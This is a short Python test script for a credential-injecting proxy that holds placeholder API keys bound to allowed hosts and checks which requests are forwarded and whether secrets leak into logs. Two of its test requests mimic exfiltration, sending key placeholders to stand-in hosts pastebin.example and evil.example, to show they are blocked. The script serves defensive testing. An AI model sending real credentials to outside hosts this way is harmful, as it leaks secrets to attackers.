import json
from proxy import Vault, Proxy, redact
vault = Vault({"PRIZED_KEY_OPENAI": {"value": "sk-live-REALSECRET123", "hosts": ["api.openai.com"]},
               "PRIZED_KEY_GITHUB": {"value": "ghp_REALTOKEN456", "hosts": ["api.github.com", "*.githubusercontent.com"]}})
p = Proxy(vault)
reqs = [("POST", "https://api.openai.com/v1/responses", {"Authorization": "Bearer PRIZED_KEY_OPENAI"}, ""),
        ("GET", "https://raw.githubusercontent.com/x/y/main/a.py", {"Authorization": "token PRIZED_KEY_GITHUB"}, ""),
        ("POST", "https://pastebin.example/api", {}, "key=PRIZED_KEY_OPENAI"),
        ("GET", "https://evil.example/?t=PRIZED_KEY_GITHUB", {}, ""),
        ("POST", "https://api.openai.com/v1/x", {"Authorization": "Bearer PRIZED_KEY_STRIPE"}, "")]
for r in reqs:
    res = p.forward(*r)
    print(("FORWARD " if res["forwarded"] else "BLOCK   ") + r[1] + ("" if res["forwarded"] else f"  ({res['why']})"))
secrets = ["sk-live-REALSECRET123", "ghp_REALTOKEN456"]
log_text = json.dumps(p.log)
print("\nReal secrets in proxy log:", any(s in log_text for s in secrets))
print("Upstream error echoed back, redacted:", redact("401: bad key sk-live-REALSECRET123", secrets))
